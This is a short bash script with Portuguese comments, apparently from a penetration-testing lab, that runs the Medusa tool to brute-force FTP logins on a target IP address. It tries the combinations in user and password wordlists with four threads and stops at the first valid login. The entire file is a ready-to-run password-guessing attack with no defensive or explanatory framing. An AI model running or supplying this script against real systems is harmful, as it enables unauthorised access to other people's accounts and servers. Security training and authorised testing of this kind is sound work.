#!/usr/bin/env bash
# =====================================================================
# 01-brute-ftp.sh  -  Forca bruta em FTP com Medusa
# Uso: ./01-brute-ftp.sh <IP_ALVO>
# =====================================================================
set -euo pipefail
ALVO="${1:?Informe o IP do alvo. Ex.: ./01-brute-ftp.sh 192.168.56.20}"
WL="$(dirname "$0")/../wordlists"

medusa -h "$ALVO" \
       -U "$WL/usuarios.txt" \
       -P "$WL/senhas.txt" \
       -M ftp \
       -t 4 -f -v 4
